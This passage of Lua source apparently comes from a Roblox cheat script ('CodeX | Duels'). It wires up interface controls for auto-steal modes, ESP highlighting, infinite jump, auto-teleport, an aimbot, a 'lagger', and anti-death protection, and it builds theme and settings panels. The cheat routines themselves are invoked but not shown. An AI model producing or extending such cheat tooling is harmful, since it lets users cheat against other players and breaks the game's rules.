        guiCorner(modeDrop,8); guiStroke(modeDrop,Color3.fromRGB(45,47,60),1)
        local normalChoice=Instance.new("TextButton",modeDrop)
        normalChoice.Size=UDim2.new(1/3,-5,0,21); normalChoice.Position=UDim2.new(0,3,0,3)
        normalChoice.BackgroundColor3=_ACC.accentBg; normalChoice.BackgroundTransparency=0.12
        normalChoice.BorderSizePixel=0; normalChoice.Text="NORMAL"; normalChoice.TextColor3=_ACC.accent
        normalChoice.Font=Enum.Font.GothamBold; normalChoice.TextSize=8; normalChoice.ZIndex=9; guiCorner(normalChoice,6)
        local semiChoice=Instance.new("TextButton",modeDrop)
        semiChoice.Size=UDim2.new(1/3,-5,0,21); semiChoice.Position=UDim2.new(1/3,2,0,3)
        semiChoice.BackgroundColor3=Color3.fromRGB(24,24,31); semiChoice.BackgroundTransparency=0.12
        semiChoice.BorderSizePixel=0; semiChoice.Text="SEMI"; semiChoice.TextColor3=Color3.fromRGB(150,152,168)
        semiChoice.Font=Enum.Font.GothamBold; semiChoice.TextSize=8; semiChoice.ZIndex=9; guiCorner(semiChoice,6)
        local semiInstaChoice=Instance.new("TextButton",modeDrop)
        semiInstaChoice.Size=UDim2.new(1/3,-5,0,21); semiInstaChoice.Position=UDim2.new(2/3,1,0,3)
        semiInstaChoice.BackgroundColor3=Color3.fromRGB(24,24,31); semiInstaChoice.BackgroundTransparency=0.12
        semiInstaChoice.BorderSizePixel=0; semiInstaChoice.Text="SEMI INSTA"; semiInstaChoice.TextColor3=Color3.fromRGB(150,152,168)
        semiInstaChoice.Font=Enum.Font.GothamBold; semiInstaChoice.TextSize=7; semiInstaChoice.TextScaled=false; semiInstaChoice.ZIndex=9; guiCorner(semiInstaChoice,6)
        local dropOpen=false
        local function setDropOpen(on)
            dropOpen=on; arrowBtn.Text=on and "^" or "v"
            tw(Row,{Size=UDim2.new(1,0,0,on and 74 or 42)},TweenInfo.new(0.24,Enum.EasingStyle.Quint,Enum.EasingDirection.Out))
            tw(modeDrop,{Size=UDim2.new(1,-24,0,on and 27 or 0)},TweenInfo.new(0.22,Enum.EasingStyle.Quint,Enum.EasingDirection.Out))
            tw(arrowBtn,{BackgroundColor3=on and _ACC.accentBg or Color3.fromRGB(28,28,34)},TweenInfo.new(0.18))
        end
        local function chooseStealMode(nextMode)
            if stealMode~=nextMode then
                local wasOn=Steal.AutoStealEnabled
                if wasOn then stopAutoSteal() end
                stealMode=nextMode; syncActiveStealSettings(); updateModeBtn(); syncStealSettingRows(true); saveConfig()
                if wasOn then startAutoSteal() end
            end
            normalChoice.BackgroundColor3=stealMode=="normal" and _ACC.accentBg or Color3.fromRGB(24,24,31)
            normalChoice.TextColor3=stealMode=="normal" and _ACC.accent or Color3.fromRGB(150,152,168)
            semiChoice.BackgroundColor3=stealMode=="op" and _ACC.accentBg or Color3.fromRGB(24,24,31)
            semiChoice.TextColor3=stealMode=="op" and _ACC.accent or Color3.fromRGB(150,152,168)
            semiInstaChoice.BackgroundColor3=stealMode=="semiInsta" and _ACC.accentBg or Color3.fromRGB(24,24,31)
            semiInstaChoice.TextColor3=stealMode=="semiInsta" and _ACC.accent or Color3.fromRGB(150,152,168)
            setDropOpen(false)
        end
        arrowBtn.MouseButton1Click:Connect(function() setDropOpen(not dropOpen) end)
        normalChoice.MouseButton1Click:Connect(function() chooseStealMode("normal") end)
        semiChoice.MouseButton1Click:Connect(function() chooseStealMode("op") end)
        semiInstaChoice.MouseButton1Click:Connect(function() chooseStealMode("semiInsta") end)
        local arrowScale=Instance.new("UIScale",arrowBtn)
        arrowBtn.MouseEnter:Connect(function()
            TweenService:Create(arrowScale,TweenInfo.new(0.16,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=1.1}):Play()
            tw(arrowBtn,{BackgroundColor3=_ACC.accentHover},TweenInfo.new(0.16))
        end)
        arrowBtn.MouseLeave:Connect(function()
            TweenService:Create(arrowScale,TweenInfo.new(0.18,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{Scale=1}):Play()
            tw(arrowBtn,{BackgroundColor3=dropOpen and _ACC.accentBg or Color3.fromRGB(28,28,34)},TweenInfo.new(0.18))
        end)
        normalChoice.MouseEnter:Connect(function() tw(normalChoice,{BackgroundColor3=_ACC.accentHover},TweenInfo.new(0.14)) end)
        normalChoice.MouseLeave:Connect(function() tw(normalChoice,{BackgroundColor3=stealMode=="normal" and _ACC.accentBg or Color3.fromRGB(24,24,31)},TweenInfo.new(0.16)) end)
        semiChoice.MouseEnter:Connect(function() tw(semiChoice,{BackgroundColor3=_ACC.accentHover},TweenInfo.new(0.14)) end)
        semiChoice.MouseLeave:Connect(function() tw(semiChoice,{BackgroundColor3=stealMode=="op" and _ACC.accentBg or Color3.fromRGB(24,24,31)},TweenInfo.new(0.16)) end)
        semiInstaChoice.MouseEnter:Connect(function() tw(semiInstaChoice,{BackgroundColor3=_ACC.accentHover},TweenInfo.new(0.14)) end)
        semiInstaChoice.MouseLeave:Connect(function() tw(semiInstaChoice,{BackgroundColor3=stealMode=="semiInsta" and _ACC.accentBg or Color3.fromRGB(24,24,31)},TweenInfo.new(0.16)) end)
        chooseStealMode(stealMode)

        
        table.insert(_themeExtRefs,{callback=function(thm)
            pcall(function()
                if stealMode=="op" or stealMode=="semiInsta" then
                    tw(modeBtn,{BackgroundColor3=thm.accentBg})
                    modeBtn.TextColor3=thm.accent
                    if modeBtnStroke then modeBtnStroke.Color=thm.accentDark end
                end
            end)
        end})

        
        local OFF_TRACK=Color3.fromRGB(32,32,38); local OFF_KNOB=Color3.fromRGB(82,82,92)
        local selectedStealTheme=THEME_DEFS[currentColorTheme] or _ACC
        local Track=Instance.new("Frame",Row)
        Track.Size=UDim2.new(0,42,0,22); Track.Position=UDim2.new(1,-54,0,10)
        Track.BackgroundColor3=Steal.AutoStealEnabled and selectedStealTheme.accentBg or OFF_TRACK
        Track.BackgroundTransparency=0.2; Track.BorderSizePixel=0
        guiCorner(Track,10)
        local TrkStroke=guiStroke(Track,Steal.AutoStealEnabled and selectedStealTheme.accentDark or Color3.fromRGB(65,65,75),1)
        local Knob=Instance.new("Frame",Track)
        Knob.Size=UDim2.new(0,18,0,18)
        Knob.Position=Steal.AutoStealEnabled and UDim2.new(1,-20,0.5,-9) or UDim2.new(0,2,0.5,-9)
        Knob.BackgroundColor3=Steal.AutoStealEnabled and selectedStealTheme.accent or OFF_KNOB
        Knob.BackgroundTransparency=Steal.AutoStealEnabled and 0.05 or 0.15
        Knob.BorderSizePixel=0; guiCorner(Knob,9)

        local statusDot=Instance.new("Frame",Row)
        statusDot.Size=UDim2.new(0,6,0,6); statusDot.Position=UDim2.new(0,0,0,0)
        statusDot.BorderSizePixel=0; statusDot.Visible=false; guiCorner(statusDot,3)
        local statusLbl=Instance.new("TextLabel",Row)
        statusLbl.Size=UDim2.new(0,0,0,0); statusLbl.Position=UDim2.new(0,0,0,0)
        statusLbl.BackgroundTransparency=1; statusLbl.TextSize=8; statusLbl.Font=Enum.Font.GothamBold; statusLbl.Visible=false
        statusLbl.TextXAlignment=Enum.TextXAlignment.Left

        local stealToggleSt=Steal.AutoStealEnabled
        local function setStealV(on)
            stealToggleSt=on
            local activeStealTheme=THEME_DEFS[currentColorTheme] or _ACC
            if on then playFeatureEffect(Row) end
            tw(Knob,{Position=on and UDim2.new(1,-20,0.5,-9) or UDim2.new(0,2,0.5,-9)})
            tw(Knob,{BackgroundColor3=on and activeStealTheme.accent or OFF_KNOB,BackgroundTransparency=on and 0.05 or 0.15})
            tw(Track,{BackgroundColor3=on and activeStealTheme.accentBg or OFF_TRACK})
            statusDot.BackgroundColor3=on and Color3.fromRGB(120,220,145) or Color3.fromRGB(78,80,94)
            statusLbl.Text=on and "ON" or "OFF"
            statusLbl.TextColor3=on and Color3.fromRGB(150,225,168) or Color3.fromRGB(100,102,118)
            if TrkStroke then TrkStroke.Color=on and activeStealTheme.accentDark or Color3.fromRGB(65,65,75) end
        end
        table.insert(_themeToggleRefs,{track=Track,trkStroke=TrkStroke,knob=Knob,
            offTrack=OFF_TRACK,offKnob=OFF_KNOB,offStroke=Color3.fromRGB(65,65,75),
            getSt=function() return stealToggleSt end})

        setStealV(stealToggleSt)
        table.insert(_themeExtRefs,{callback=function(thm)
            pcall(function()
                topGlow.BackgroundColor3=thm.accent; arrowBtn.TextColor3=thm.accent; arrowStroke.Color=thm.accentDark
            end)
        end})

        local ToggleBtn=Instance.new("TextButton",Row)
        ToggleBtn.Size=UDim2.new(0,42,0,22); ToggleBtn.Position=UDim2.new(1,-54,0,10)
        ToggleBtn.BackgroundTransparency=1; ToggleBtn.Text=""; ToggleBtn.ZIndex=8
        ToggleBtn.MouseButton1Click:Connect(function()
            stealToggleSt=not stealToggleSt; setStealV(stealToggleSt)
            Steal.AutoStealEnabled=stealToggleSt
            if stealToggleSt then startAutoSteal() else stopAutoSteal() end
            saveConfig()
        end)

        local hov=Instance.new("TextButton",Row)
        hov.Size=UDim2.new(1,0,1,0); hov.BackgroundTransparency=1; hov.Text=""; hov.ZIndex=0
        hov.MouseEnter:Connect(function() tw(Row,{BackgroundTransparency=0.05,BackgroundColor3=_slotHoverColor()}); autoStealStroke.Transparency=.42 end)
        hov.MouseLeave:Connect(function() tw(Row,{BackgroundTransparency=0.25,BackgroundColor3=Color3.fromRGB(11,11,17)}); autoStealStroke.Transparency=.58 end)
    end

    addToggleRow(b,"Ragdoll Steal Time",ragdollStealTimeEnabled,2,nil,function(on)
        ragdollStealTimeEnabled=on
        if not on then ragdollStealPaused=false end
        saveConfig()
    end)
    local function refreshModeSettings(mode)
        if stealMode==mode then syncActiveStealSettings() end
        saveConfig()
    end
    local function addModeSettingRows(mode,orderBase)
        local cfg=STEAL_MODE_CONFIG[mode]
        if mode=="semiInsta" then
            local presetRow,_setPreset=_GACC.extras.addDropdownRow(b,"Steal Preset",{"73","75","80","86","90"},cfg.preset,orderBase,function(value)
                cfg.preset=tostring(value)
                refreshModeSettings(mode)
            end)
            stealSettingRows[mode].preset=presetRow
            stealSettingRows[mode].radius=addInputRow(b,"Steal Radius",cfg.radius,orderBase+1,function(v)
                cfg.radius=math.clamp(tonumber(v) or cfg.radius,1,500)
                cfg.scanRadius=cfg.radius
                refreshModeSettings(mode)
            end)
            return
        end
        stealSettingRows[mode].radius=addInputRow(b,"Steal Radius",cfg.radius,orderBase,function(v)
            cfg.radius=math.clamp(tonumber(v) or cfg.radius,1,500)
            if mode=="normal" then cfg.scanRadius=cfg.radius end
            if mode=="normal" then cfg.fireRadius=cfg.radius end
            if mode=="op" then cfg.fireRadius=cfg.radius end
            refreshModeSettings(mode)
        end)
        stealSettingRows[mode].holdMin=addInputRow(b,"Hold Min (s)",cfg.holdMin,orderBase+1,function(v)
            cfg.holdMin=math.clamp(tonumber(v) or cfg.holdMin,.1,10)
            if cfg.holdMax<cfg.holdMin then cfg.holdMax=cfg.holdMin end
            cfg.duration=cfg.holdMax
            refreshModeSettings(mode)
        end)
        stealSettingRows[mode].holdMax=addInputRow(b,"Hold Max (s)",cfg.holdMax,orderBase+2,function(v)
            cfg.holdMax=math.clamp(tonumber(v) or cfg.holdMax,cfg.holdMin,20)
            cfg.duration=cfg.holdMax
            refreshModeSettings(mode)
        end)
    end
    addModeSettingRows("normal",3)
    addModeSettingRows("op",6)
    addModeSettingRows("semiInsta",9)
    syncStealSettingRows(false)
    local _,enemyBaseCarryVisual=addToggleRow(b,"Enemy Base Carry",_GACC.autoCarryEnemyBaseEnabled,18,nil,function(on)
        _GACC.autoCarryEnemyBaseEnabled=on==true
        if on then
            if _GACC.startAutoCarryEnemyBase then _GACC.startAutoCarryEnemyBase() end
        elseif _GACC.stopAutoCarryEnemyBase then
            _GACC.stopAutoCarryEnemyBase()
        end
        saveConfig()
    end)
    _GACC.autoCarryEnemyBaseVisual=enemyBaseCarryVisual
    addInputRow(b,"Enemy Base Range",_GACC.autoCarryEnemyBaseRange,19,function(value)
        _GACC.autoCarryEnemyBaseRange=math.clamp(tonumber(value) or 35,5,150)
        saveConfig()
    end)
    local _,svInfJump=addToggleRow(b,"Infinite Jump",infJumpEnabled,20,nil,function(on)
        infJumpEnabled=on; if on then startHoldInfJump() else stopHoldInfJump() end; saveConfig()
    end)
    setInfJumpVisual=svInfJump
    end

    do local b=mkSection(cp,"AFTER DROP",4)
    _GACC.extras.addDropdownRow(b,"Action After Drop",AFTER_DROP_ACTION_OPTIONS,afterDropActionMode,1,function(name)
        afterDropActionMode=name
        afterDropActionEnabled=name~="Off"
        saveConfig()
    end)
    end

    do local b=mkSection(cp,"ESP",6)
    local _,setEspVisual=_GACC.extras.addDropdownRow(b,"ESP / Highlight",{
        "Off","Box Outline","Box Full","Character Outline","Character Full"
    },espMode,1,function(mode)
        setESP(mode)
        saveConfig()
    end)
    espModeSetVisual=setEspVisual
    local _,setEspLinesVisual=addToggleRow(b,"ESP Lines",espLinesEnabled,2,nil,function(on)
        if on then startESPLines() else stopESPLines() end
        saveConfig()
    end)
    espLinesSetVisual=setEspLinesVisual
    addToggleRow(b,"Enemy Avatars",enemyAvatarsEnabled,3,nil,function(on)
        enemyAvatarsEnabled=on==true
        if enemyAvatarsEnabled then startEnemyAvatars() else stopEnemyAvatars() end
        saveConfig()
    end)
    end

    do local b=mkSection(misc,"PROTECTION",2)
    addToggleRow(b,"Anti Die",antiDieEnabled,1,nil,function(on)
        if on then startAntiDie() else stopAntiDie() end
        saveConfig()
    end)
    addToggleRow(b,"Anti Fling",antiFlingEnabled,2,nil,function(on)
        if on then startAntiFling() else stopAntiFling() end
        saveConfig()
    end)
    local _,safeModeVisual=addToggleRow(b,"Safe Mode",_GACC.safeModeEnabled,3,nil,function(on)
        _GACC.safeModeEnabled=on==true
        if not _GACC.safeModeEnabled then
            _GACC.safeModeActive=false
        elseif _GACC.safeBlocked and _GACC.safeBlocked() then
            _GACC.enforceSafeMode()
        end
        saveConfig()
    end)
    _GACC.safeModeVisual=safeModeVisual
    end

    do local b=mkSection(misc,"GALAXY",3)
    addToggleRow(b,"Galaxy Mode",galaxyEnabled,1,nil,function(on)
        if on then startGalaxy() else stopGalaxy() end
        saveConfig()
    end)
    addSliderRow(b,"Gravity %",galaxyGravityPercent,25,130,2,function(value)
        galaxyGravityPercent=value
        if galaxyEnabled then adjustGalaxyJump();updateGalaxyForce() end
    end,function()
        saveConfig()
    end)
    end

    end 

    
    do
    local mv=CategoryRefs.contents["Movement"]
    -- Auto TP controls remain in Combat; Infinite Jump now sits directly
    -- beneath the Auto Steal settings.
    do local b=mkSection(CategoryRefs.contents["Combat"],"MOVEMENT ASSISTS",9)
    local _,svAutoTP=addToggleRow(b,"Auto TP",autoTPEnabled,1,nil,function(on) autoTPEnabled=on;if on then startAutoTP() else stopAutoTP() end;saveConfig() end)
    setAutoTPVisual=svAutoTP
    addInputRow(b,"TP Height",autoTPHeight,2,function(v) if v>=0 and v<=500 then autoTPHeight=v end;saveConfig() end)
    end

    do local b=mkSection(CategoryRefs.contents["Combat"],"MOBILE CONTROLS",9)
    mobileControlsSectionRef=b.Parent
    addToggleRow(b,"Circle Buttons",circleButtonsEnabled,1,nil,function(on)
        circleButtonsEnabled=on
        if _GACC.refreshMobileShape then _GACC.refreshMobileShape() end
        saveConfig()
    end)
    addToggleRow(b,"Show Mobile UI",mobileButtonsEnabled,2,nil,function(on)
        mobileButtonsEnabled=on
        if mobGuiRef then mobGuiRef.Enabled=on end
        saveConfig()
    end)
    addInputRow(b,"Button Size",mobileButtonsSize,3,function(v)
        mobileButtonsSize=math.clamp(math.floor(v+.5),44,110)
        if _GACC.refreshMobileSize then _GACC.refreshMobileSize() end
        saveConfig()
    end)
    addToggleRow(b,"Button Drag Per Button",perButtonDragEnabled,4,nil,function(on)
        perButtonDragEnabled=on;saveConfig()
    end)
    addToggleRow(b,"Lock Mobile Buttons",mobileButtonsLocked,5,nil,function(on)
        mobileButtonsLocked=on
        if _GACC.refreshMobileLock then _GACC.refreshMobileLock() end
        saveConfig()
    end)
    addToggleRow(b,"Group Mobile Buttons",_GACC.mobileButtonsGrouped,6,nil,function(on)
        _GACC.mobileButtonsGrouped=on
        if _GACC.refreshMobileGroup then _GACC.refreshMobileGroup() end
        saveConfig()
    end)
    addActionRow(b,"Reset Mobile Buttons",nil,function()
        if _GACC.resetMobileButtons then _GACC.resetMobileButtons() end
    end,7)
    placeActionSection()
    end

    -- Every remaining slot formerly shown under Movement now sits at the
    -- bottom of Visuals.
    do local b=mkSection(CategoryRefs.contents["Visuals"],"MOBILE BUTTON VISIBILITY",10)
    local mobileVisibilitySpecs={
        {"reset","Insta Reset"},{"tpDown","TP Down"},{"drop","Drop"},
        {"autoRight","Auto Right"},{"autoLeft","Auto Left"},{"desync","TP Bat"},
        {"aimbot","Bat Aimbot"},{"lagger","Lagger"},{"carry","Carry Speed"},
    }
    for order,spec in ipairs(mobileVisibilitySpecs) do
        local id,label=spec[1],spec[2]
        local visibilityId=id
        addToggleRow(b,label,mobileButtonVisibility[visibilityId]~=false,order,nil,function(on)
            mobileButtonVisibility[visibilityId]=on
            if _GACC.refreshMobileGroup then _GACC.refreshMobileGroup() end
            saveConfig()
        end)
    end
    end

    end 

    
    applyColorTheme = function(name)
        local thm = THEME_DEFS[name]; if not thm then return end
        currentColorTheme = name
        _G.__CODEXCC_THEME_NAME=name
        
        _ACC.accent=thm.accent; _ACC.accentDark=thm.accentDark
        _ACC.accentBg=thm.accentBg; _ACC.accentHover=thm.accentHover
        _ACC.accentRowHover=thm.accentRowHover
        
        _GACC.accent=thm.accent; _GACC.accentDark=thm.accentDark
        _GACC.accentBg=thm.accentBg; _GACC.accentHover=thm.accentHover
        _GACC.accentRowHover=thm.accentRowHover
        refreshHighlightColors()
        
        for _,_r in ipairs(_themeExtRefs) do pcall(_r.callback,thm) end
        
        C.blue=thm.accent; C.accent=thm.accent; C.accentDark=thm.accentDark
        C.accentBg=thm.accentBg; C.accentHover=thm.accentHover; C.accentRowHover=thm.accentRowHover
        
        for _,f in ipairs(_themeSeps)       do pcall(function() f.BackgroundColor3=thm.accent end) end
        for _,f in ipairs(_themeScrollbars) do pcall(function() f.ScrollBarImageColor3=thm.accent end) end
        for _,stroke in ipairs(_themeOutlineRefs) do pcall(function() stroke.Color=thm.accentDark end) end
        for _,label in ipairs(_themeSlotTextRefs) do pcall(function() label.TextColor3=thm.accent end) end
        for _,input in ipairs(_themeInputRefs) do pcall(function()
            input.box.TextColor3=thm.accent
            input.stroke.Color=thm.accent
        end) end
        for _,r in ipairs(_themeSectRefs)   do
            pcall(function() r.arrow.TextColor3=thm.accent end)
            pcall(function() r.lbl.TextColor3=thm.accentDark end)
        end
        for _,tb in ipairs(_themeTabBtns) do
            pcall(function()
                local ac=(CategoryRefs.active==tb.name)
                tb.btn.TextColor3 = ac and thm.accent or Color3.fromRGB(188,190,206)
                if ac then
                    local badge=tb.btn.Parent:FindFirstChild("Badge")
                    if badge then
                        badge.BackgroundColor3=Color3.fromRGB(0,0,0)
                        badge.BackgroundTransparency=0
                        local badgeText=badge:FindFirstChildOfClass("TextLabel")
                        if badgeText then badgeText.TextColor3=thm.accent end
                    end
                end
            end)
        end
        for name,stroke in pairs(CategoryRefs.strokes) do
            pcall(function()
                local active=CategoryRefs.active==name
                stroke.Color=thm.accent
                stroke.Transparency=active and SIDEBAR_ACTIVE_STROKE_TRANSPARENCY or SIDEBAR_INACTIVE_STROKE_TRANSPARENCY
                stroke.Thickness=active and 1.5 or 1.2
            end)
        end
        for _,ind in ipairs(_themeTabInds) do pcall(function() ind.BackgroundColor3=thm.accent end) end
        
        for _,tgl in ipairs(_themeToggleRefs) do pcall(function()
            local on=tgl.getSt()
            tgl.track.BackgroundColor3=on and thm.accentBg or tgl.offTrack
            tgl.knob.BackgroundColor3=on and thm.accent or tgl.offKnob
            if tgl.glow then tgl.glow.Color=on and thm.accent or tgl.offKnob end
            if tgl.trkStroke then tgl.trkStroke.Color=on and thm.accentDark or tgl.offStroke end
        end) end
        for _,ab in ipairs(_themeActBtns)  do
            pcall(function() ab.BackgroundColor3=thm.accentBg end)
            pcall(function() ab.TextColor3=thm.accent end)
        end
        for _,kb in ipairs(_themeKbLabels) do
            pcall(function() kb.BackgroundColor3=thm.accentBg end)
            pcall(function() kb.TextColor3=thm.accent end)
        end
        
        for _,s in ipairs(_themeSwatchStrokes) do
            local ac=(s.name==name)
            TweenService:Create(s.stroke,TweenInfo.new(0.15),{
                Color=ac and Color3.fromRGB(255,255,255) or Color3.fromRGB(60,60,70),
                Transparency=ac and 0.05 or 0.5, Thickness=ac and 2.5 or 1
            }):Play()
        end

        applyBackgroundImage()
        
        saveConfig()
    end

    -- Full visual/keybind settings popup opened by the top-right gear.
    do
        local camera=workspace.CurrentCamera
        local viewport=camera and camera.ViewportSize or Vector2.new(800,650)
        local function getSettingsSize(v)
            local compact=DEVICE_IS_MOBILE or v.X<600
            return math.min(compact and 300 or 330,math.max(250,v.X-24)),
                math.min(compact and 405 or 435,math.max(320,v.Y-58))
        end
        local settingsWidth,settingsHeight=getSettingsSize(viewport)
        local settingsLayer=Instance.new("ScreenGui")
        settingsLayer.Name="CodeXCCSettingsLayer"
        settingsLayer.ResetOnSpawn=false
        settingsLayer.IgnoreGuiInset=true
        settingsLayer.ZIndexBehavior=Enum.ZIndexBehavior.Sibling
        settingsLayer.DisplayOrder=120
        settingsLayer.Parent=PlayerGui
        local settingsPanel=Instance.new("Frame")
        settingsPanel.Name="CodeXCCExternalSettings"
        settingsPanel.Parent=settingsLayer
        settingsPanel.AnchorPoint=Vector2.new(.5,.5)
        settingsPanel.Position=UDim2.new(.5,0,.5,-16)
        settingsPanel.Size=UDim2.fromOffset(settingsWidth,settingsHeight)
        for _,child in ipairs(settingsPanel:GetChildren()) do child:Destroy() end
        settingsPanel.BackgroundColor3=Color3.fromRGB(5,5,5); settingsPanel.BackgroundTransparency=.02
        settingsPanel.BorderSizePixel=0; settingsPanel.Visible=false; settingsPanel.ZIndex=40
        settingsPanel.ClipsDescendants=true; guiCorner(settingsPanel,12)
        if camera then
            camera:GetPropertyChangedSignal("ViewportSize"):Connect(function()
                if settingsPanel and settingsPanel.Parent then
                    local width,height=getSettingsSize(camera.ViewportSize)
                    settingsPanel.Size=UDim2.fromOffset(width,height)
                end
            end)
        end
        local panelStroke=guiStroke(settingsPanel,_ACC.accentDark,1.4)
        SettingsPanelRef=settingsPanel; GuiRefs.externalSettings=settingsPanel
        local settingsBg=Instance.new("ImageLabel",settingsPanel)
        settingsBg.Name="SettingsBackgroundImage"; settingsBg.Size=UDim2.new(1,-4,1,-4); settingsBg.Position=UDim2.fromOffset(2,2)
        settingsBg.BackgroundTransparency=1; settingsBg.BorderSizePixel=0; settingsBg.ScaleType=Enum.ScaleType.Crop
        -- Keep the settings shell genuinely black even when a saved GUI image
        -- is active; the image remains as a very subtle texture instead of
        -- turning the settings pages blue or purple.
        settingsBg.ImageTransparency=.82; settingsBg:SetAttribute("CodeXBackgroundTransparency",.82)
        settingsBg.ZIndex=40; settingsBg.Visible=false; settingsBg.ClipsDescendants=true; guiCorner(settingsBg,10)
        table.insert(_backgroundImageRefs,settingsBg); applyBackgroundImage()
        table.insert(_themeExtRefs,{callback=function(thm) pcall(function()
            panelStroke.Color=thm.accentDark
            settingsPanel.BackgroundColor3=Color3.fromRGB(5,5,5)
        end) end})

        local settingsHeader=Instance.new("Frame",settingsPanel)
        settingsHeader.Size=UDim2.new(1,-4,0,54); settingsHeader.Position=UDim2.fromOffset(2,2); settingsHeader.BackgroundColor3=Color3.fromRGB(10,10,10)
        settingsHeader.BorderSizePixel=0; settingsHeader.ZIndex=41; settingsHeader.ClipsDescendants=true; guiCorner(settingsHeader,10)
        local headerGrad=Instance.new("UIGradient",settingsHeader)
        headerGrad.Color=ColorSequence.new(Color3.fromRGB(18,18,18),Color3.fromRGB(2,2,2)); headerGrad.Rotation=12
        local headerTitle=Instance.new("TextLabel",settingsHeader)
        headerTitle.Size=UDim2.new(1,-76,0,21); headerTitle.Position=UDim2.fromOffset(14,2); headerTitle.BackgroundTransparency=1
        headerTitle.Text="CodeX | Duels | Settings"; headerTitle.TextColor3=Color3.fromRGB(240,243,252)
        headerTitle.Font=Enum.Font.GothamBlack; headerTitle.TextSize=13; headerTitle.TextXAlignment=Enum.TextXAlignment.Left; headerTitle.ZIndex=42
        local headerTitleShimmer=Instance.new("UIGradient",headerTitle)
        headerTitleShimmer.Color=_gAccentGrad(0)
        headerTitleShimmer.Transparency=NumberSequence.new(0)
        local headerDiscord=Instance.new("TextLabel",settingsHeader)
        headerDiscord.Size=UDim2.new(1,-76,0,15); headerDiscord.Position=UDim2.fromOffset(14,27); headerDiscord.BackgroundTransparency=1
        headerDiscord.Text="discord.gg/CodeXDuels"; headerDiscord.TextColor3=C.textDim
        headerDiscord.Font=Enum.Font.GothamBold; headerDiscord.TextSize=9; headerDiscord.TextXAlignment=Enum.TextXAlignment.Left; headerDiscord.ZIndex=42
        local headerDiscordShimmer=Instance.new("UIGradient",headerDiscord)
        headerDiscordShimmer.Color=_gAccentGrad(0)
        headerDiscordShimmer.Transparency=NumberSequence.new(0)
        local function runHeaderShimmer(label,gradient)
            task.spawn(function()
                while label and label.Parent do
                    local now=tick()
                    gradient.Offset=Vector2.new(math.sin(now*.65)*.55,0)
                    gradient.Rotation=0
                    gradient.Color=_gAccentGrad(now)
                    gradient.Transparency=NumberSequence.new(0)
                    task.wait(0.03)
                end
            end)
        end
        runHeaderShimmer(headerTitle,headerTitleShimmer)
        runHeaderShimmer(headerDiscord,headerDiscordShimmer)
        local closeSettings=Instance.new("TextButton",settingsHeader)
        closeSettings.Size=UDim2.fromOffset(28,26); closeSettings.Position=UDim2.new(1,-33,0,5)
        closeSettings.BackgroundColor3=Color3.fromRGB(20,20,20); closeSettings.BorderSizePixel=0; closeSettings.Text="×"
        closeSettings.TextColor3=Color3.fromRGB(225,228,240); closeSettings.Font=Enum.Font.GothamBlack; closeSettings.TextSize=18; closeSettings.ZIndex=43
        guiCorner(closeSettings,7)
        makeDraggable_cyber(settingsHeader,settingsPanel)
        closeSettings.MouseButton1Click:Connect(function() settingsPanel.Visible=false end)

        local tabNames={"BACKGROUNDS","KEYBOARD","CONTROLLER"}
        local tabWidth=1/#tabNames
        local pages,tabButtons={},{}
        local function makeSettingsPage(name)
            local page=Instance.new("ScrollingFrame",settingsPanel)
            page.Name=name.."Page"; page.Size=UDim2.new(1,-16,1,-96); page.Position=UDim2.fromOffset(8,90)
            page.BackgroundTransparency=1; page.BorderSizePixel=0; page.ScrollBarThickness=3; page.ScrollBarImageColor3=_ACC.accent
            page.ScrollingDirection=Enum.ScrollingDirection.Y; page.Active=true; page.Visible=false; page.ZIndex=41
            pages[name]=page
            return page
        end
        for i,name in ipairs(tabNames) do
            local tab=Instance.new("TextButton",settingsPanel)
            tab.Size=UDim2.new(tabWidth,-5,0,26); tab.Position=UDim2.new((i-1)*tabWidth+0.005,0,0,60)
            tab.BackgroundColor3=Color3.fromRGB(14,14,14); tab.BorderSizePixel=0; tab.Text=name
            tab.TextColor3=Color3.fromRGB(170,170,170); tab.Font=Enum.Font.GothamBold; tab.TextSize=7; tab.ZIndex=42
            guiCorner(tab,6); tabButtons[name]=tab
        end
        local function selectSettingsPage(name)
            for pageName,page in pairs(pages) do page.Visible=pageName==name end
            for tabName,tab in pairs(tabButtons) do
                local active=tabName==name
                tab.BackgroundColor3=active and _ACC.accentBg or Color3.fromRGB(14,14,14)
                tab.TextColor3=active and _ACC.accent or Color3.fromRGB(170,170,170)
            end
        end
        for name,tab in pairs(tabButtons) do tab.MouseButton1Click:Connect(function() selectSettingsPage(name) end) end

        local function addCategoryHeader(parent,category,layoutOrder)
            local header=Instance.new("Frame",parent)
            header.Name="CategoryHeader"
            header.Size=UDim2.new(1,-12,0,38)
            header.Position=UDim2.fromOffset(6,2)
            header.BackgroundTransparency=1
            header.BorderSizePixel=0
            header.ZIndex=42
            if layoutOrder ~= nil then header.LayoutOrder=layoutOrder end
            local title=Instance.new("TextLabel",header)
            title.Size=UDim2.new(1,0,0,18)
            title.Position=UDim2.fromOffset(0,0)
            title.BackgroundTransparency=1
            title.Text="CodeX | Duels  //  "..tostring(category)
            title.TextColor3=Color3.fromRGB(240,243,252)
            title.Font=Enum.Font.GothamBlack
            title.TextSize=12
            title.TextXAlignment=Enum.TextXAlignment.Left
            title.ZIndex=43
            local titleShimmer=Instance.new("UIGradient",title)
            titleShimmer.Color=_gAccentGrad(0)
            titleShimmer.Transparency=NumberSequence.new(0)
            runHeaderShimmer(title,titleShimmer)
            local discord=Instance.new("TextLabel",header)
            discord.Size=UDim2.new(1,0,0,14)
            discord.Position=UDim2.fromOffset(0,20)
            discord.BackgroundTransparency=1
            discord.Text="discord.gg/CodeXDuels"
            discord.TextColor3=C.textDim
            discord.Font=Enum.Font.GothamBold
            discord.TextSize=9
            discord.TextXAlignment=Enum.TextXAlignment.Left
            discord.ZIndex=43
            local discordShimmer=Instance.new("UIGradient",discord)
            discordShimmer.Color=_gAccentGrad(0)
            discordShimmer.Transparency=NumberSequence.new(0)
            runHeaderShimmer(discord,discordShimmer)
            return header
        end

        local backgroundsPage=makeSettingsPage("BACKGROUNDS")
        addCategoryHeader(backgroundsPage,"BACKGROUNDS")
        local backgroundRefs={}
        local function refreshBackgroundSelection()
            for _,ref in ipairs(backgroundRefs) do
                local selected=backgroundEnabled and backgroundIndex==ref.index
                ref.stroke.Color=selected and _ACC.accent or Color3.fromRGB(58,60,74)
                ref.stroke.Thickness=selected and 2.4 or 1
                ref.stroke.Transparency=selected and .02 or .55
            end
        end
        local function chooseBackground(index)
            if BACKGROUND_OPTIONS[index] then
                backgroundEnabled=true
